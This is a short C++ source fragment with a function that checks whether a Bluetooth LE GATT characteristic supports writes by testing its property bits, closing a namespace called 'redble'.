
bool gatt_char_writable(const GattProfile &p, const char *uuid16) {
    const GattChar *c = p.find_char(uuid16);
    return c != nullptr && c->props_known && (c->props & 0x0C) != 0;
}

}  // namespace redble
